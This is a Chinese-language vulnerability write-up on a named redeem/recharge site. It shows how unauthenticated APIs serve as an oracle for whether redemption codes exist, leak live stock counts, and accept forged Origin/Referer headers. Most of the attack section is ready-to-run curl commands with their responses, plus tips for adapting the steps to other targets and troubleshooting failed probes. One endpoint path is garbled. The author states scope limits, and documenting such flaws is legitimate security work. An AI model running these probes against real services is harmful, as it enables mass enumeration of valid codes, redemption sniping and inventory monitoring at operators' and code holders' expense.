# hwaitool.net 兑换凭证批量查询接口零鉴权 CDK 存在性 oracle

## 一、适用面与原理

自研代充/兑换站把「查兑换凭证状态」做成了公开 API，但只在前端做同源提示，服务端未挂任何身份校验：

- `POST /api/card-recharge/query` 接收一个 `cdks` 字段（前端约定换行分隔、单次最多 100 张），逐条返回该码的 `status`（`invalid` / `missing` / `unused` / `used`）+ `info` + `message`，并回一份六项计数 `summary`（`errors` / `exists` / `invalid` / `missing` / `total` / `unused` / `used`）。
- 单请求多卡、逐条独立判定、整体始终 HTTP 200 不整批拒绝 ⇒ 可低成本放大成 CDK 存在性/可用性探测。
- 同族 `GET /api/card-recharge/stock` 零鉴权返回实时库存（`available` / `total`），是资金下发链路的下游指标。
- 同族 CDKEY 校验面（材料中记为 `POST /api/gpt-soucommand execution validation/verify`，路径以目标前端 chunk 现取为准）零鉴权，业务码 `cdk.not_found` 可与命中态区分，构成第二条独立 oracle。
- `POST /api/card-recharge/match` 的「同源校验」只比对可伪造的 `Origin`/`Referer` 请求头：不带 → 403「请求来源异常」；带上站点自身值 → 放行进入业务逻辑（404「未识别到可用兑换凭证」）。
- `/api/card-recharge/channel3/status` 同样零鉴权可调。

危害：本应「必须持卡才能查」的兑换入口，变成任何人可批量标定「哪些 CDK 真实存在 / 未使用 / 已使用」的 oracle，并可读取实时库存；为后续抢兑、撞码、库存挤兑提供精确打击面。

## 二、前置条件

1. 目标公网可达，任意 HTTP 客户端即可。
2. 零账号、零 Cookie、零 Authorization、零验证码。
3. 请求头伪造 `Origin: https://<host>` 与 `Referer: https://<host>/chong/redeem` 即可通过软同源校验。
4. 只投自造的、格式合法但不存在的兑换凭证；不提交真实 CDK，不触碰 redeem 写面。

## 三、请求与判据

### 0) 端点面来源

`/chong` 与 `/chong/batch` 页面引用的 Next.js chunk（前端契约）中可还原出上述路由与参数格式；前端文案自述「每行一个 CDKEY，一次最多查询 100 个，查询后可看到状态、商品、提示和账号」，与后端行为一致。换目标时先从页面 chunk 里 grep `/api/` 现取路径，不要照抄本条的怪异字符串。

### 1) 单卡基线（oracle 成立的第一态）

```bash
curl -sk --noproxy '*' -X POST "https://<host>/api/card-recharge/query" \
  -H 'Content-Type: application/json' \
  -H "Origin: https://<host>" \
  -H "Referer: https://<host>/chong/redeem" \
  --data '{"cdks":"TEST-0000-0000"}'
```

```text
HTTP/2 200  content-type: application/json
{"results":[{"cdk":"TEST-0000-0000","info":null,"message":"兑换凭证格式不正确","status":"invalid"}],
 "success":true,
 "summary":{"errors":0,"exists":0,"invalid":1,"missing":0,"total":1,"unused":0,"used":0}}
```

判据：零凭据拿到 200 + 逐卡 `status`；`summary.total` 与投递条数一致。

### 2) 批量放大（8 条自造码，换行分隔）

```bash
curl -sk --noproxy '*' -X POST "https://<host>/api/card-recharge/query" \
  -H 'Content-Type: application/json' \
  -H "Origin: https://<host>" -H "Referer: https://<host>/chong/redeem" \
  --data '{"cdks":"AAAAAAAA\nBBBBBBBB\nCCCCCCCC\n12345678\nZZZZZZZZ\nTEST-0000-0000\nAAAA-BBBB-CCCC\n1234-5678-9012"}'
```

```text
HTTP/2 200 / 806 bytes
{"results":[{"cdk":"AAAAAAAA","status":"invalid"}, ... 共 8 项 ...],
 "success":true,"summary":{"errors":0,"exists":0,"invalid":8,"missing":0,"total":8,"unused":0,"used":0}}
```

判据：单请求多卡、逐条独立判定、整体 200 ⇒ 可放大。三种结果的语义：

| status | 含义 |
|---|---|
| `invalid` | 格式不合法（本地/服务端格式校验拒绝，不能据此判断存在性） |
| `missing` | 格式合法但库中不存在 |
| `unused` | 存在且未使用 ⇒ 有效可用凭证 |
| `used` | 存在但已被使用 |

> 本轮边界内只投了自造的不存在码，**未观测到 `unused`/`used`/`exists>0` 的命中态**；命中态语义来自前端渲染字段与接口契约，未经真实 CDK 验证。后续如需闭环，只在授权允许时用自有真实凭证验证「exists/unused 计数递增」这一步。

### 3) 实时库存泄露

```bash
curl -sk --noproxy '*' "https://<host>/api/card-recharge/stock" \
  -H "Origin: https://<host>" -H "Referer: https://<host>/chong/redeem"
```

```text
HTTP/2 200
{"count":"14","data":{"available":14,"total":14},"success":true}
```

判据：`available`/`total` 实时变化，可直接用于库存监控；零鉴权。

### 4) 第二条独立 oracle（CDKEY 校验面）

```bash
curl -sk --noproxy '*' -X POST "https://<host>/api/gpt-<...>/verify" \
  -H 'Content-Type: application/json' \
  --data '{"app":"chatgpt","code":"AAAAAAAA"}'
```

```text
HTTP/2 200
{"data":{"status_code":"cdk.not_found","status_hint":"CDKEY 不存在"},
 "msg":"CDKEY 不存在","success":false,"code":"cdk.not_found"}
```

判据：`code=cdk.not_found` 为「不存在」分支，与命中态（success=true / 其它 code）可区分；该族另有 `/query/batch` 批量面。

### 5) match 的软同源校验可绕过（对照组必做）

```bash
# A: 带 Origin/Referer
curl -sk --noproxy '*' -X POST "https://<host>/api/card-recharge/match" \
  -H 'Content-Type: application/json' -H 'X-Recharge-Handoff: memory-v2' \
  -H "Origin: https://<host>" -H "Referer: https://<host>/chong" \
  --data '{"code":"TEST-0000-0000"}'
# → HTTP 404 {"error":"未识别到可用兑换凭证，请检查后重试"}（已进入业务逻辑）

# B: 同请求删除 Origin/Referer 后重放
# → HTTP 403 {"error":"请求来源异常，请刷新页面后重试"}
```

判据：403→404 的翻转证明来源校验只看请求头，不构成任何访问控制。注意 A 的 404 是「码不存在」的正常业务分支，不是漏洞证明；漏洞证明是「无凭据可驱动业务路由」这一点。

### 6) 同族裸奔接口

```text
POST /api/card-recharge/channel3/status  →  400 {"code":"CARD_INVALID","error":"兑换凭证格式不正确"}（零鉴权）
```

## 四、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 全部 403「请求来源异常」 | 漏了 Origin/Referer，或被前置 WAF 拦 |
| 全部请求超时 / TLS 异常 / 响应形态异常 | 走了本机 mitm 或企业代理；改 `curl --noproxy '*'` 直连 |
| 所有码都 `invalid` | 投的码不满足格式（长度/字符集/连字符），先投几种格式探边界 |
| 单请求多条只判第一条 | 分隔符不对（前端是换行 `\n`，不是逗号） |
| 接口 404 / 路径不存在 | 路由来自前端 chunk，随构建变化，需按当前 chunk 现取 |
| 出现 hCaptcha | 该面走了另一条带验证码的入口；本条命中的是纯 API 面 |

## 五、影响边界（不超卖）

- 已证实：零凭据可调、可批量、逐条判定、库存可读、软同源可绕。
- 未证实（未做）：未提交真实兑换凭证、未枚举真实 CDK、未调用 `/redeem` 写面、未验证 `unused`/`used` 命中态、未做任何凭据强度验证。
- 结论定位：这是**暴露面/存在性 oracle + 库存泄露**，不是直接提权或资金损失。要升级成资金链结论，必须另证「用真实有效 CDK 走通兑换并到账」。